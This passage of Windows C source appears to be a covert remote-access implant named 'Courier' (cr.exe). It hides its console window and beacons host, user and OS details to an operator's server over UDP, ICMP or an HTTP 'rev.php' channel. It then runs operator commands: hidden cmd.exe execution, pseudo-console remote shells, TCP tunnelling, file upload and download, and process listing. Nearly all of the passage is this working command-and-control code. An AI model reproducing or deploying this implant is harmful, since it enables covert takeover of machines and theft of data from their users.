                    ((unsigned)f[11] << 8) | f[12]))
            return;
    }
    if (type == T_ACKHELLO) {
        memcpy(g_token, f + HDR_LEN, len >= 4 ? 4 : len);
        g_connected = 1;
        g_last_pong = now_ms();
        g_seq = 1;
        g_expect = (unsigned short)(seq + 1);
        if (!g_expect)
            g_expect = 1;
        g_ob_count = 0;
        memset(g_rxq_len, 0, sizeof(g_rxq_len));
        send_ack();
        return;
    }
    if (!g_connected)
        return;
    if (ack)
        q_ack(ack);
    if (seq == 0 && type == T_ACK)
        return;
    if (seq != g_expect) {
        if ((short)(seq - g_expect) > 0) {
            rxq_put(f, n);
            return;
        }
        send_ack();
        return;
    }
    g_expect = (unsigned short)(g_expect + 1);
    if (!g_expect)
        g_expect = 1;
    send_ack();

    switch (type) {
    case T_PING:
        g_last_pong = now_ms();
        q_frame(T_PONG, 0, 0, NULL, 0);
        break;
    case T_PONG:
        g_last_pong = now_ms();
        break;
    case T_BYE:
        g_die = 1;
        break;
    case T_OPEN: {
        char target[256] = "";
        int tl;
        if (len < 1) {
            q_frame(T_OPENERR, sid, 0, "leer", 4);
            break;
        }
        tl = len - 1 > 255 ? 255 : len - 1;
        memcpy(target, f + HDR_LEN + 1, (size_t)tl);
        target[tl] = 0;
        do_open(sid, f[HDR_LEN], target);
        break;
    }
    case T_STREAM:
        if (sid >= 1 && sid <= MAX_SID && g_streams[sid]) {
            stream_t *st = g_streams[sid];
            if (st->kind == K_TCP) {
                int off = 0;
                while (off < (int)len) {
                    int w = send(st->sock, (const char *)f + HDR_LEN + off,
                                 (int)len - off, 0);
                    if (w > 0) {
                        off += w;
                        continue;
                    }
                    if (w == SOCKET_ERROR && WSAGetLastError() == WSAEWOULDBLOCK) {
                        Sleep(1);
                        continue;
                    }
                    break;
                }
            } else if (st->in != INVALID_HANDLE_VALUE) {
                DWORD w = 0;
                if (st->conpty) {
                    WriteFile(st->in, f + HDR_LEN, len, &w, NULL);
                } else {
                    int k;
                    for (k = 0; k < (int)len; k++) {
                        if (f[HDR_LEN + k] == '\r' && (k + 1 >= (int)len ||
                                                       f[HDR_LEN + k + 1] != '\n'))
                            WriteFile(st->in, "\r\n", 2, &w, NULL);
                        else
                            WriteFile(st->in, f + HDR_LEN + k, 1, &w, NULL);
                    }
                }
            }
        }
        break;
    case T_CLOSE:
        stream_close(sid);
        break;
    case T_DATA:
        if (g_put_fd != INVALID_HANDLE_VALUE) {
            put_data(f + HDR_LEN, len, flags & F_LAST);
        } else {
            static char line[4096];
            int c = len < (int)sizeof(line) - 1 ? len : (int)sizeof(line) - 1;
            memcpy(line, f + HDR_LEN, (size_t)c);
            line[c] = 0;
            if (!(flags & F_START) && !strncmp(line, "put ", 4)) {
                cmd_put(line + 4);
            } else if (g_busy) {
                if (g_pend_n < 8) {
                    memcpy(g_pend[g_pend_n], line, (size_t)c + 1);
                    g_pend_n++;
                }
            } else {
                g_busy = 1;
                dispatch(line);
                g_busy = 0;
            }
        }
        break;
    }
    rxq_drain();
}

static void pump_rx_once(void)
{
    int guard = 0;

    if (g_web_mode)
        return;
    if (g_icmp_mode) {
        if (g_rx_len > 0) {
            int n = g_rx_len;
            g_rx_len = 0;
            handle(g_rx, n);
        }
        return;
    }
    while (guard++ < 64) {
        fd_set rf;
        struct timeval tv = { 0, 0 };
        unsigned char buf[FRAME_MAX];
        int r;

        FD_ZERO(&rf);
        FD_SET(g_udp, &rf);
        if (select(0, &rf, NULL, NULL, &tv) <= 0)
            return;
        r = recv(g_udp, (char *)buf, sizeof(buf), 0);
        if (r <= 0)
            return;
        handle(buf, r);
    }
}

static void pump_streams(void)
{
    unsigned char tmp[1000];
    int sid, i, m;

    for (sid = 1; sid <= MAX_SID; sid++) {
        stream_t *st = g_streams[sid];
        if (!st)
            continue;
        for (i = 0; i < 8; i++) {
            m = ring_get(st, tmp, sizeof(tmp));
            if (!m)
                break;
            wait_slot();
            q_frame(T_STREAM, (unsigned char)sid, 0, tmp, m);
        }
        if (st->eof && ring_len(st) == 0) {
            q_frame(T_CLOSE, (unsigned char)sid, 0, NULL, 0);
            g_streams[sid] = NULL;
            stream_destroy(st);
        }
    }
}

static void cmd_exec(const char *c)
{
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE in_r = INVALID_HANDLE_VALUE, in_w = INVALID_HANDLE_VALUE;
    HANDLE out_r = INVALID_HANDLE_VALUE, out_w = INVALID_HANDLE_VALUE;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    char line[8192];
    unsigned char buf[1000];
    DWORD r, rc = 0;

    snprintf(line, sizeof(line), "cmd.exe /d /s /c \"%s\"", c);
    if (!CreatePipe(&in_r, &in_w, &sa, 0) || !CreatePipe(&out_r, &out_w, &sa, 0)) {
        out_str("exec: Pipe-Fehler\r\n", 0);
        return;
    }
    SetHandleInformation(in_w, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(out_r, HANDLE_FLAG_INHERIT, 0);
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput = in_r;
    si.hStdOutput = out_w;
    si.hStdError = out_w;
    if (!CreateProcessA(NULL, line, NULL, NULL, TRUE, CREATE_NO_WINDOW,
                        NULL, NULL, &si, &pi)) {
        CloseHandle(in_r);
        CloseHandle(in_w);
        CloseHandle(out_r);
        CloseHandle(out_w);
        out_str("exec: Start fehlgeschlagen\r\n", 0);
        return;
    }
    CloseHandle(in_r);
    CloseHandle(in_w);
    CloseHandle(out_w);
    while (ReadFile(out_r, buf, sizeof(buf), &r, NULL) && r > 0)
        out_write(buf, (int)r, 0, 1);
    CloseHandle(out_r);
    WaitForSingleObject(pi.hProcess, 5000);
    GetExitCodeProcess(pi.hProcess, &rc);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    snprintf((char *)buf, sizeof(buf), "\r\n[rc=%lu]\r\n", rc);
    out_str((char *)buf, 0);
}

static void cmd_whoami(void)
{
    char user[256] = "?", host[256] = "?", line[800];
    DWORD n = sizeof(user), hn = sizeof(host);
    const char *dom = getenv("USERDOMAIN");

    GetUserNameA(user, &n);
    GetComputerNameA(host, &hn);
    snprintf(line, sizeof(line), "%s\\%s@%s\r\n", dom ? dom : "?", user, host);
    out_str(line, 0);
}

static void cmd_ps(void)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe;
    char line[MAX_PATH + 64];

    if (snap == INVALID_HANDLE_VALUE) {
        out_str("ps: Snapshot fehlgeschlagen\r\n", 0);
        return;
    }
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            snprintf(line, sizeof(line), "%7lu %7lu  %s\r\n",
                     (unsigned long)pe.th32ProcessID,
                     (unsigned long)pe.th32ParentProcessID, pe.szExeFile);
            out_str(line, 0);
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    out_str("\r\n", 0);
}

static void hide_window(void)
{
    HWND h = GetConsoleWindow();
    if (h)
        ShowWindow(h, SW_HIDE);
}

int main(int argc, char **argv)
{
    WSADATA wsa;
    unsigned char hello[1024];
    char host[256] = "?", user[256] = "?", os[128];
    const char *peer = NULL;
    int port = 443, hello_tries = HELLO_TRIES, i, n = 0;
    DWORD seed;
    LARGE_INTEGER pc;
    OSVERSIONINFOA vi;

    g_dbg = getenv("CR_DEBUG") != NULL;
    hello_tries = HELLO_LIMIT();
    if (argc >= 4 && !strcmp(argv[1], "-w")) {
        g_web_mode = 1;
        if (!url_parse(argv[2])) {
            MessageBoxA(NULL, "URL ungueltig: http://host/pfad/rev.php", "Courier",
                        MB_ICONERROR);
            return 1;
        }
        snprintf(g_web_key, sizeof(g_web_key), "%s", argv[3]);
    } else if (argc >= 3 && !strcmp(argv[1], "-i")) {
        g_icmp_mode = 1;
        peer = argv[2];
    } else if (argc >= 2 && strcmp(argv[1], "-i")) {
        peer = argv[1];
        if (argc >= 3) {
            port = atoi(argv[2]);
            if (port <= 0 || port > 65535)
                port = 443;
        }
    } else {
        MessageBoxA(NULL, "cr.exe <IP> [Port]  |  cr.exe -i <IP>  |  cr.exe -w <URL> <Key>",
                    "Courier",
                    MB_ICONINFORMATION);
        return 1;
    }

    hide_window();
    {
        HMODULE k32 = GetModuleHandleA("kernel32.dll");
        if (k32) {
            pCreatePC = (PFN_CreatePseudoConsole)(void *)GetProcAddress(k32, "CreatePseudoConsole");
            pClosePC = (PFN_ClosePseudoConsole)(void *)GetProcAddress(k32, "ClosePseudoConsole");
        }
    }
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
        return 1;

    memset(&g_peer, 0, sizeof(g_peer));
    g_peer.sin_family = AF_INET;
    g_peer.sin_port = htons((unsigned short)port);
    if (peer)
        g_peer.sin_addr.s_addr = inet_addr(peer);
    else
        g_peer.sin_addr.s_addr = INADDR_NONE;
    if (peer && g_peer.sin_addr.s_addr == INADDR_NONE) {
        struct addrinfo hints, *res = NULL;
        memset(&hints, 0, sizeof(hints));
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_DGRAM;
        if (getaddrinfo(peer, NULL, &hints, &res) != 0 || !res)
            return 1;
        memcpy(&g_peer, res->ai_addr, sizeof(g_peer));
        g_peer.sin_port = htons((unsigned short)port);
        freeaddrinfo(res);
    }

    if (g_web_mode) {
        /* kein Socket */
    } else if (g_icmp_mode) {
        g_icmp = IcmpCreateFile();
        if (g_icmp == INVALID_HANDLE_VALUE)
            return 1;
    } else {
        u_long nb = 1;
        g_udp = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
        if (g_udp == INVALID_SOCKET)
            return 1;
        ioctlsocket(g_udp, FIONBIO, &nb);
        connect(g_udp, (struct sockaddr *)&g_peer, sizeof(g_peer));
    }

    QueryPerformanceCounter(&pc);
    seed = GetTickCount() ^ pc.LowPart ^ GetCurrentProcessId() ^ pc.HighPart;
    for (i = 0; i < 4; i++) {
        seed = seed * 1103515245u + 12345u;
        g_cid[i] = (unsigned char)(seed >> 16);
    }
    if (!g_cid[0])
        g_cid[0] = 1;
    if (g_web_mode)
        snprintf(g_web_sid, sizeof(g_web_sid), "%02x%02x%02x%02x",
                 g_cid[0], g_cid[1], g_cid[2], g_cid[3]);

    GetComputerNameA(host, &(DWORD){ sizeof(host) });
    GetUserNameA(user, &(DWORD){ sizeof(user) });
    memset(&vi, 0, sizeof(vi));
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (GetVersionExA(&vi))
        snprintf(os, sizeof(os), "Windows %lu.%lu.%lu",
                 (unsigned long)vi.dwMajorVersion, (unsigned long)vi.dwMinorVersion,
                 (unsigned long)vi.dwBuildNumber);
    else
        snprintf(os, sizeof(os), "Windows");

    hello[n++] = VERSION;
    memcpy(hello + n, g_cid, 4);
    n += 4;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s", host) + 1;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s", user) + 1;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s", os) + 1;
    n += snprintf((char *)hello + n, sizeof(hello) - (size_t)n, "%s",
                  sizeof(void *) == 8 ? "x86_64" : "i686") + 1;

    g_seq = 1;
    g_expect = 1;
    g_next_hello = now_ms();
    g_next_ping = now_ms();

    while (!g_die) {
        DWORD t = now_ms();

        if (!g_connected && (long)(t - g_next_hello) >= 0) {
            if (!hello_tries--)
                break;
            q_frame(T_HELLO, 0, 0, hello, n);
            g_next_hello = t + HELLO_MS;
        }
        if (g_connected) {
            if ((DWORD)(t - g_last_pong) > DEAD_MS) {
                g_connected = 0;
                g_ob_count = 0;
                hello_tries = HELLO_LIMIT();
                g_next_hello = t;
            } else if (g_sleep_until <= t && (long)(t - g_next_ping) >= 0) {
                q_frame(T_PING, 0, 0, NULL, 0);
        if (g_icmp_mode)
            g_next_ping = t + 600;
        else
            g_next_ping = t + PING_MS;
            }
        }

        if (g_web_mode) {
            int pr;
            web_flush();
            pr = web_poll();
            q_transmit();
            web_flush();
            if (pr < 0)
                Sleep(250);                /* Webspace weg (503): nicht heizen */
        } else if (g_icmp_mode) {
            q_transmit();
            pump_rx_once();
            q_transmit();
        } else {
            fd_set rf;
            struct timeval tv = { 0, 15000 };
            FD_ZERO(&rf);
            FD_SET(g_udp, &rf);
            if (select(0, &rf, NULL, NULL, &tv) > 0)
                pump_rx_once();
            q_transmit();
        }
        pump_streams();
        while (g_pend_n) {
            char tmp[4096];
            memcpy(tmp, g_pend[0], sizeof(tmp));
            memmove(g_pend[0], g_pend[1], sizeof(g_pend[0]) * (size_t)(g_pend_n - 1));
            g_pend_n--;
            g_busy = 1;
            dispatch(tmp);
            g_busy = 0;
        }
        Sleep(g_icmp_mode ? 5 : 10);
    }

    {
        unsigned char f[FRAME_MAX];
        for (i = 0; i < 3; i++) {
            int fl = frame_make(f, T_BYE, 0, 0, g_seq++, g_expect, NULL, 0);
            t_send(f, fl);
            Sleep(60);
        }
    }
    for (i = 1; i <= MAX_SID; i++)
        if (g_streams[i])
            stream_close((unsigned char)i);
    if (g_udp != INVALID_SOCKET)
        closesocket(g_udp);
    if (g_icmp)
        IcmpCloseHandle(g_icmp);
    WSACleanup();
    return 0;
}

static void dispatch(char *line)
{
    char full[8192], *verb = line, *arg;

    while (*verb == ' ')
        verb++;
    if (!*verb)
        return;
    arg = strchr(verb, ' ');
    if (arg) {
        *arg++ = 0;
        while (*arg == ' ')
            arg++;
    } else {
        arg = verb + strlen(verb);
    }

    if (!strcmp(verb, "pwd")) cmd_pwd();
    else if (!strcmp(verb, "cd")) cmd_cd(arg);
    else if (!strcmp(verb, "ls") || !strcmp(verb, "dir")) cmd_ls(arg);
    else if (!strcmp(verb, "cat") || !strcmp(verb, "get")) cmd_cat(arg);
    else if (!strcmp(verb, "put")) cmd_put(arg);
    else if (!strcmp(verb, "whoami")) cmd_whoami();
    else if (!strcmp(verb, "ps")) cmd_ps();
    else if (!strcmp(verb, "sleep")) {
        g_sleep_until = now_ms() + (DWORD)atoi(arg) * 1000;
        out_str("...\r\n", 0);
    } else if (!strcmp(verb, "shell")) {
        out_str("Shell kommt vom Server (OPEN); Verb bleibt als Marker.\r\n", 0);
    } else if (!strcmp(verb, "die") || !strcmp(verb, "bye")) {
        q_frame(T_BYE, 0, 0, NULL, 0);
        g_die = 1;
    } else if (!strcmp(verb, "x") || !strcmp(verb, "!") || !strcmp(verb, "exec")) {
        cmd_exec(arg);
    } else {
        snprintf(full, sizeof(full), "%s %s", verb, arg);
        cmd_exec(full);
    }
}

